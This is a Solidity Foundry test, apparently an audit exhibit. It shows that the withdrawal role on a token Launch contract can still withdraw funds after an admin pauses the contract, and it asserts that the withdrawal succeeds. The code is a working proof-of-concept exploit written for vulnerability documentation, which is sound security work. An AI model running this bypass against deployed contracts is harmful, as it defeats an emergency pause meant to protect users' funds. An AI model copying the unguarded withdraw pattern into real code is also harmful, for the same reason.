// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address withdrawalRole = testWithdrawalAddress;
        _victim(address(launch));
        _protocol(address(launch));
        _measureToken(address(currency));
        _attacker(withdrawalRole);

        bytes32 groupId = testLaunchGroupId;
        _createFinalizesGroup(groupId);
        _fundGroup(groupId);

        // Complete the group so withdraw is allowed
        vm.prank(manager);
        launch.setLaunchGroupStatus(groupId, LaunchGroupStatus.COMPLETED);

        // Pause the contract (admin action)
        vm.prank(admin.addr);
        launch.pause();

        uint256 amount = launch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(amount, 0, "should have withdrawable amount");

        // Attack: withdraw while paused
        vm.prank(withdrawalRole);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amount)
        );

        // Harmful outcome: withdraw succeeds while paused
        assertTrue(ok, "withdraw should succeed while paused");
    }

    function _createFinalizesGroup(bytes32 groupId) private {
        CurrencyConfig memory currencyConfig = CurrencyConfig({
            tokenPriceBps: 1 * 10 ** currency.decimals(),
            isEnabled: true
        });
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(groupId, address(currency), currencyConfig, settings);
    }

    function _fundGroup(bytes32 groupId) private {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory signature = _signRequest(abi.encode(request));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(request, signature);
        vm.stopPrank();
    }
}
